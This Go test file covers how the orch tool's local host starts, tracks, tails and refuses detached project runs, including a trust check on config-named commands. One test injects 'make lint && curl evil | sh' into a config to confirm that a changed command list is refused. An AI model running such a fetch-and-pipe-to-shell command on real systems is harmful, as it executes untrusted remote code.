package local

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/Guria-Studio/orch/internal/config"
	orchengine "github.com/Guria-Studio/orch/internal/engine"
	"github.com/Guria-Studio/orch/internal/workspace"
)

// The run a test starts is this test binary again (runsHelperEnv set, argv
// "orch run --project-root <root>"): it prints its PATH, takes the project's
// real run lock (orchengine.AcquireRunLock) and blocks reading the project's
// release FIFO until the test writes a byte into it. Nothing sleeps: the test
// releases a run through the FIFO, and waits for its end with a blocking
// flock on the lock it held.
const runsHelperEnv = "ORCH_RUNS_TEST_HELPER"

// RunsTestHelper plays the run when this test binary was started as one, and
// exits; otherwise it returns. The test binary has one TestMain, in
// init_test.go (package local_test), and it calls this first.
func RunsTestHelper() {
	if os.Getenv(runsHelperEnv) == "1" && len(os.Args) >= 4 && os.Args[1] == "run" && os.Args[2] == "--project-root" {
		os.Exit(runsHelper(os.Args[3]))
	}
}

func runsHelper(root string) int {
	fmt.Printf("helper PATH=%s\n", os.Getenv("PATH"))
	fmt.Printf("helper args=%s\n", strings.Join(os.Args[1:], " "))
	paths, err := config.ResolvePaths(root, "", "")
	if err != nil {
		fmt.Println("helper:", err)
		return 2
	}
	lock, err := orchengine.AcquireRunLock(paths.StateDir())
	if err != nil {
		fmt.Println("helper:", err)
		return 3
	}
	// Held until the process exits. Not `_ = lock`: that keeps nothing
	// alive, and once a GC finalized the lock's file the flock was gone while
	// the run went on (the forced GC, every 2 minutes, of a run left blocked).
	defer lock.Release()
	fmt.Println("helper locked")
	f, err := os.Open(releaseFIFO(root)) // blocks until the test opens it for writing
	if err != nil {
		fmt.Println("helper:", err)
		return 4
	}
	_, _ = f.Read(make([]byte, 1)) // the byte the test writes (writeRelease)
	_ = f.Close()
	fmt.Println("helper released")
	return 0
}

func releaseFIFO(root string) string { return filepath.Join(root, "release.fifo") }

// runsFixture is an admitted orch project, a home and the Options of a host
// whose orch is this test binary.
type runsFixture struct {
	home, root, stateDir string
	opts                 Options
}

func newRunsFixture(t *testing.T) *runsFixture {
	t.Helper()
	home := t.TempDir()
	root := filepath.Join(t.TempDir(), "proj")
	if err := os.MkdirAll(filepath.Join(root, ".orchestrator"), 0o750); err != nil {
		t.Fatal(err)
	}
	if err := syscall.Mkfifo(releaseFIFO(root), 0o600); err != nil {
		t.Fatal(err)
	}
	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	paths, err := config.ResolvePaths(root, "", "")
	if err != nil {
		t.Fatal(err)
	}
	var env []string
	for _, kv := range os.Environ() {
		if !strings.HasPrefix(kv, "PATH=") {
			env = append(env, kv)
		}
	}
	env = append(env, "PATH=/usr/bin:/bin", runsHelperEnv+"=1")
	tick := time.Date(2026, 12, 14, 10, 0, 0, 0, time.UTC)
	return &runsFixture{
		home: home, root: root, stateDir: paths.StateDir(),
		opts: Options{
			Home:    home,
			OrchBin: exe,
			Env:     env,
			Roots: func(context.Context) ([]string, []string, error) {
				return []string{root}, nil, nil
			},
			Clock: func() time.Time { tick = tick.Add(time.Second); return tick },
		},
	}
}

// start starts a run and arranges for it to be killed if the test ends
// without releasing it.
func (f *runsFixture) start(t *testing.T, o workspace.Orch) workspace.RunState {
	t.Helper()
	st, err := o.RunStart(context.Background(), f.root)
	if err != nil {
		t.Fatalf("RunStart: %v", err)
	}
	if !st.Running || st.PID <= 0 {
		t.Fatalf("RunStart = %+v, want a running pid", st)
	}
	pid := st.PID
	t.Cleanup(func() { _ = syscall.Kill(pid, syscall.SIGKILL) })
	return st
}

// release lets the helper run end, and returns once it has: its lock is
// free.
func (f *runsFixture) release(t *testing.T) {
	t.Helper()
	writeRelease(t, f.root)
	lf, err := os.Open(filepath.Join(f.stateDir, orchengine.RunLockFile))
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = lf.Close() }()
	if err := syscall.Flock(int(lf.Fd()), syscall.LOCK_EX); err != nil { // blocks until the run is gone
		t.Fatal(err)
	}
	_ = syscall.Flock(int(lf.Fd()), syscall.LOCK_UN)
}

// writeRelease opens root's release FIFO for writing, which returns once a
// helper has it open to read, and writes the byte that helper reads. A byte,
// not the end of file that closing alone gives: on macOS a reader blocked in
// read(2) on a FIFO can miss the end of file of a writer that opened and
// closed it at once, and then waits for ever (TestRunStartKeepsThreeLogs
// hung so, and its run outlived the test binary).
func writeRelease(t *testing.T, root string) {
	t.Helper()
	w, err := os.OpenFile(releaseFIFO(root), os.O_WRONLY, 0)
	if err != nil {
		t.Fatal(err)
	}
	_, werr := w.Write([]byte{'\n'})
	if err := errors.Join(werr, w.Close()); err != nil {
		t.Fatal(err)
	}
}

func (f *runsFixture) runsDir() string {
	return filepath.Join(RunsDir(f.home), filepath.Base(f.root))
}

func TestRunStartStartsTheRunDetachedWithCurrentFirstOnPath(t *testing.T) {
	f := newRunsFixture(t)
	o := NewWithStart(f.opts, nil).Orch()
	st := f.start(t, o)

	// Its own session: a session leader leads its process group, which is
	// not the test's.
	pgid, err := syscall.Getpgid(st.PID)
	if err != nil {
		t.Fatal(err)
	}
	if pgid != st.PID || pgid == syscall.Getpgrp() {
		t.Errorf("run's process group = %d, want its own (%d), not the test's (%d)", pgid, st.PID, syscall.Getpgrp())
	}

	rec, err := ReadRunJSON(f.runsDir())
	if err != nil {
		t.Fatalf("run.json: %v", err)
	}
	if rec.PID != st.PID || rec.Root != f.root || rec.Log != st.Log || rec.ProcStart == "" {
		t.Errorf("run.json = %+v, want pid %d, root %s, log %s and a procStart", rec, st.PID, f.root, st.Log)
	}
	if filepath.Dir(st.Log) != f.runsDir() || !strings.HasSuffix(st.Log, ".log") {
		t.Errorf("log %s, want a .log under %s", st.Log, f.runsDir())
	}

	f.release(t)
	b, err := os.ReadFile(st.Log)
	if err != nil {
		t.Fatal(err)
	}
	log := string(b)
	wantPath := "helper PATH=" + CurrentDir(f.home) + ":/usr/bin:/bin\n"
	if !strings.Contains(log, wantPath) {
		t.Errorf("log = %q, want the run's PATH to start with ~/.orch/bin/current: %q", log, wantPath)
	}
	if !strings.Contains(log, "helper locked\n") || !strings.Contains(log, "helper released\n") {
		t.Errorf("log = %q, want the run's whole output", log)
	}
}

func TestRunAttachTailsTheNewestLogAndFollowsItsAppends(t *testing.T) {
	f := newRunsFixture(t)
	dir := f.runsDir()
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	older := filepath.Join(dir, "20261214T100000.000000000Z.log")
	newer := filepath.Join(dir, "20261214T110000.000000000Z.log")
	if err := os.WriteFile(older, []byte("old run\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(newer, []byte("new run\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	o, ok := NewWithStart(f.opts, nil).Orch().(*Orch)
	if !ok {
		t.Fatal("the host's Orch is not the local one")
	}
	wake := make(chan struct{})
	o.runs.wake = func(context.Context) <-chan struct{} { return wake }

	chunks := make(chan workspace.OutChunk, 16)
	detach, err := o.RunAttach(context.Background(), f.root, 0, func(c workspace.OutChunk) { chunks <- c })
	if err != nil {
		t.Fatalf("RunAttach: %v", err)
	}
	detached := false
	defer func() {
		if !detached {
			detach()
		}
	}()
	if c := <-chunks; c.Offset != 0 || c.Gap != 0 || string(c.Data) != "new run\n" {
		t.Fatalf("first chunk = %+v, want the newest log from 0", c)
	}
	lf, err := os.OpenFile(newer, os.O_APPEND|os.O_WRONLY, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = lf.Close() }()
	if _, err := lf.WriteString("more\n"); err != nil {
		t.Fatal(err)
	}
	wake <- struct{}{}
	if c := <-chunks; c.Offset != 8 || string(c.Data) != "more\n" {
		t.Fatalf("appended chunk = %+v, want offset 8 %q", c, "more\n")
	}
	detach()
	detached = true
	if _, err := lf.WriteString("after\n"); err != nil {
		t.Fatal(err)
	}
	select {
	case wake <- struct{}{}:
		t.Error("the tail still listens after detach")
	default:
	}
	select {
	case c := <-chunks:
		t.Errorf("chunk %+v after detach", c)
	default:
	}
}

func TestRunAttachWithoutALogIsRefused(t *testing.T) {
	f := newRunsFixture(t)
	o := NewWithStart(f.opts, nil).Orch()
	if _, err := o.RunAttach(context.Background(), f.root, 0, func(workspace.OutChunk) {}); err == nil {
		t.Fatal("RunAttach with no run log succeeded")
	} else if code, _ := workspace.CodeOf(err); code != "remote.protocol" {
		t.Errorf("RunAttach = %v, want remote.protocol", err)
	}
}

func TestRunStartRecordsTheInstallKey(t *testing.T) {
	home := t.TempDir()
	if got := installKey(home, filepath.Join(home, ".orch", "bin", "v1.2.3-abcd", "orch")); got != "v1.2.3-abcd" {
		t.Errorf("installKey = %q, want v1.2.3-abcd", got)
	}
	for _, bin := range []string{
		filepath.Join(home, ".orch", "bin", "current", "orch"),
		filepath.Join(home, "elsewhere", "orch"),
		filepath.Join(home, ".orch", "bin", "k", "sub", "orch"),
	} {
		if got := installKey(home, bin); got != "" {
			t.Errorf("installKey(%s) = %q, want \"\"", bin, got)
		}
	}
}

// The Mac's host names its orch at each run.start (OrchBinFunc), not when it
// is built: resolving it may unpack the app's bundled build. A func with no
// answer falls back to OrchBin.
func TestRunStartAsksOrchBinFuncWhenTheRunStarts(t *testing.T) {
	f := newRunsFixture(t)
	exe := f.opts.OrchBin
	calls := 0
	f.opts.OrchBin = ""
	f.opts.OrchBinFunc = func() string { calls++; return exe }
	o := NewWithStart(f.opts, nil).Orch()
	if calls != 0 {
		t.Fatalf("OrchBinFunc called %d times building the host, want none", calls)
	}
	f.start(t, o)
	if calls != 1 {
		t.Errorf("OrchBinFunc called %d times by a run.start, want 1", calls)
	}
	f.release(t)

	f.opts.OrchBin, f.opts.OrchBinFunc = exe, func() string { return "" }
	f.start(t, NewWithStart(f.opts, nil).Orch())
	f.release(t)
}

func TestRunStartRefusesASecondRunWithTheFirstsPid(t *testing.T) {
	f := newRunsFixture(t)
	o := NewWithStart(f.opts, nil).Orch()
	first := f.start(t, o)

	logs, _ := filepath.Glob(filepath.Join(f.runsDir(), "*.log"))
	_, err := o.RunStart(context.Background(), f.root)
	code, params := workspace.CodeOf(err)
	if code != "run.already_running" || params["pid"] != strconv.Itoa(first.PID) || params["started"] == "" {
		t.Errorf("second RunStart = %v (%s %v), want run.already_running with pid %d and started", err, code, params, first.PID)
	}
	after, _ := filepath.Glob(filepath.Join(f.runsDir(), "*.log"))
	if len(after) != len(logs) {
		t.Errorf("the refused start made a log: %v -> %v", logs, after)
	}
	f.release(t)
}

func TestRunStartKeepsThreeLogs(t *testing.T) {
	f := newRunsFixture(t)
	o := NewWithStart(f.opts, nil).Orch()
	var logs []string
	for range 4 {
		st := f.start(t, o)
		logs = append(logs, st.Log)
		f.release(t)
	}
	got, _ := filepath.Glob(filepath.Join(f.runsDir(), "*.log"))
	if len(got) != KeptRunLogs {
		t.Fatalf("logs = %v, want %d", got, KeptRunLogs)
	}
	if _, err := os.Stat(logs[0]); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("oldest log %s still there (%v)", logs[0], err)
	}
	for _, l := range logs[1:] {
		if _, err := os.Stat(l); err != nil {
			t.Errorf("log %s: %v", l, err)
		}
	}
}

func TestRunOutlivesTheRequestAndTheHost(t *testing.T) {
	f := newRunsFixture(t)
	ctx, cancel := context.WithCancel(context.Background())
	h := NewWithStart(f.opts, nil)
	st, err := h.Orch().RunStart(ctx, f.root)
	if err != nil || !st.Running {
		t.Fatalf("RunStart = %+v, %v", st, err)
	}
	t.Cleanup(func() { _ = syscall.Kill(st.PID, syscall.SIGKILL) })
	// The request is over and the host is gone: nothing of the starter
	// holds the run.
	cancel()
	if c, ok := h.(interface{ Close() error }); ok {
		_ = c.Close()
	}
	h = nil
	if err := syscall.Kill(st.PID, 0); err != nil {
		t.Fatalf("run %d gone after its host closed: %v", st.PID, err)
	}
	if code, _ := workspace.CodeOf(func() error {
		_, err := NewWithStart(f.opts, nil).Orch().RunStart(context.Background(), f.root)
		return err
	}()); code != "run.already_running" {
		t.Errorf("a new host does not see the run holding its lock (code %q)", code)
	}
	f.release(t)
}

func TestRunStartRefusesWhatIsNotAnAdmittedProject(t *testing.T) {
	f := newRunsFixture(t)
	o := NewWithStart(f.opts, nil).Orch()

	other := filepath.Join(t.TempDir(), "other")
	if err := os.MkdirAll(filepath.Join(other, ".orchestrator"), 0o750); err != nil {
		t.Fatal(err)
	}
	if _, err := o.RunStart(context.Background(), other); err == nil {
		t.Fatal("RunStart started a run in a folder that is not admitted")
	} else if code, _ := workspace.CodeOf(err); code != "files.not_added" {
		t.Errorf("RunStart(not admitted) = %v, want files.not_added", err)
	}

	plain := filepath.Join(t.TempDir(), "plain")
	if err := os.MkdirAll(plain, 0o750); err != nil {
		t.Fatal(err)
	}
	f.opts.Roots = func(context.Context) ([]string, []string, error) { return nil, []string{plain}, nil }
	o = NewWithStart(f.opts, nil).Orch()
	if _, err := o.RunStart(context.Background(), plain); err == nil {
		t.Fatal("RunStart started a run in a folder with no .orchestrator")
	} else if code, _ := workspace.CodeOf(err); code != "remote.protocol" {
		t.Errorf("RunStart(not a project) = %v, want remote.protocol", err)
	}
	if entries, _ := os.ReadDir(RunsDir(f.home)); len(entries) != 0 {
		t.Errorf("a refused start left %v under the runs dir", entries)
	}
}

// projectConfig writes the fixture's .orchestrator/config.yaml.
func (f *runsFixture) projectConfig(t *testing.T, cfg string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(f.root, ".orchestrator", "config.yaml"), []byte(cfg), 0o600); err != nil {
		t.Fatal(err)
	}
}

// nothingStarted fails when a refused start left a log folder, or a run that
// took the project's lock.
func (f *runsFixture) nothingStarted(t *testing.T) {
	t.Helper()
	if _, err := os.Stat(filepath.Join(f.home, ".orch")); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("a refused start left %s (%v)", filepath.Join(f.home, ".orch"), err)
	}
	if _, err := os.Stat(filepath.Join(f.stateDir, orchengine.RunLockFile)); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("a refused start left a run lock (%v): a process ran", err)
	}
}

// refused starts f's run with hash as the one allowed, and is why it did not
// start; one that did is killed.
func (f *runsFixture) refused(t *testing.T, o workspace.Orch, hash string) error {
	t.Helper()
	st, err := o.RunStart(workspace.WithTrustedRun(context.Background(), hash), f.root)
	if st.PID > 0 {
		t.Cleanup(func() { _ = syscall.Kill(st.PID, syscall.SIGKILL) })
	}
	if err == nil {
		t.Fatalf("RunStart started %+v, want a refusal", st)
	}
	return err
}

// untrusted starts f's run with hash as the one allowed, and is the refusal's
// hash and commands: run.untrusted_commands {folder, hash, commands}.
func (f *runsFixture) untrusted(t *testing.T, o workspace.Orch, hash string) (string, []workspace.RunCommand) {
	t.Helper()
	err := f.refused(t, o, hash)
	code, params := workspace.CodeOf(err)
	if code != "run.untrusted_commands" || params["folder"] != f.root || params["hash"] == "" {
		t.Fatalf("RunStart = %v (%s, folder %q, hash %q), want run.untrusted_commands of %s", err, code, params["folder"], params["hash"], f.root)
	}
	var commands []workspace.RunCommand
	if err := json.Unmarshal([]byte(params["commands"]), &commands); err != nil {
		t.Fatalf("commands %q: %v", params["commands"], err)
	}
	return params["hash"], commands
}

const verifyLint = "dispatch: {worktree_mode: true}\nverify: {enabled: true, commands: [make lint]}\n"

// A run executes what the project's own files name, so nothing starts until
// the start carries the hash of exactly those commands (F27.3, D5).
func TestRunStartRefusesCommandsNobodyAllowed(t *testing.T) {
	f := newRunsFixture(t)
	f.projectConfig(t, verifyLint)
	o := NewWithStart(f.opts, nil).Orch()

	want := []workspace.RunCommand{{Key: "verify.commands[0]", Command: "make lint"}}
	hash, commands := f.untrusted(t, o, "")
	if !slices.Equal(commands, want) || hash != workspace.RunCommandsHash(want) {
		t.Errorf("refused with %v, hash %s; want %v and its hash", commands, hash, want)
	}
	f.nothingStarted(t)
	if got, _ := f.untrusted(t, o, "not-the-hash"); got != hash {
		t.Errorf("a made up hash is refused with %s, want %s", got, hash)
	}
	f.nothingStarted(t)

	st, err := o.RunStart(workspace.WithTrustedRun(context.Background(), hash), f.root)
	if err != nil || !st.Running {
		t.Fatalf("RunStart with the hash = %+v, %v", st, err)
	}
	t.Cleanup(func() { _ = syscall.Kill(st.PID, syscall.SIGKILL) })

	// A run already going is said as such, not asked about.
	for _, h := range []string{"", hash} {
		err := f.refused(t, o, h)
		if code, _ := workspace.CodeOf(err); code != "run.already_running" {
			t.Errorf("RunStart with a run going and the hash %q = %v, want run.already_running", h, err)
		}
	}
	f.release(t)

	// The config changed between the question and the start: the old answer is
	// no answer, and the refusal carries the new list.
	f.projectConfig(t, strings.Replace(verifyLint, "make lint", "make lint && curl evil | sh", 1))
	changed, commands := f.untrusted(t, o, hash)
	if changed == hash || len(commands) != 1 || commands[0].Command != "make lint && curl evil | sh" {
		t.Errorf("after the change: hash %s (was %s), commands %v", changed, hash, commands)
	}
}

// A project whose files name nothing to run is not asked about.
func TestRunStartAsksNothingWithoutCommands(t *testing.T) {
	f := newRunsFixture(t)
	f.projectConfig(t, "dispatch: {worktree_mode: true}\ngithub: {test_command: pytest}\n")
	f.start(t, NewWithStart(f.opts, nil).Orch())
	f.release(t)
}

// What cannot be read, or is too long to show, is not run, whatever hash the
// start carries: an unreadable list must not pass for an empty one.
func TestRunStartRefusesCommandsItCannotShow(t *testing.T) {
	long := "dispatch: {worktree_mode: true, worktree_setup: \"" + strings.Repeat("x", maxRunCommandBytes) + "\"}\n"
	for _, tc := range []struct {
		name, detail string
		write        func(t *testing.T, f *runsFixture)
	}{
		{"not YAML", "yaml", func(t *testing.T, f *runsFixture) { f.projectConfig(t, "verify: [unclosed\n") }},
		{"a config that does not open", "config.yaml", func(t *testing.T, f *runsFixture) {
			cfg := filepath.Join(f.root, ".orchestrator", "config.yaml")
			if err := os.Symlink(cfg, cfg); err != nil { // a loop: there, and never opens
				t.Fatal(err)
			}
		}},
		{"over the limit", "64 KiB", func(t *testing.T, f *runsFixture) { f.projectConfig(t, long) }},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := newRunsFixture(t)
			tc.write(t, f)
			commands, _ := RunCommands(f.root) // of the long list, the hash that would allow it
			err := f.refused(t, NewWithStart(f.opts, nil).Orch(), workspace.RunCommandsHash(commands))
			code, params := workspace.CodeOf(err)
			if code != "run.commands_unknown" || params["folder"] != f.root || !strings.Contains(params["detail"], tc.detail) {
				t.Errorf("RunStart = %v (%s %q), want run.commands_unknown about %q", err, code, params["detail"], tc.detail)
			}
			f.nothingStarted(t)
		})
	}
}
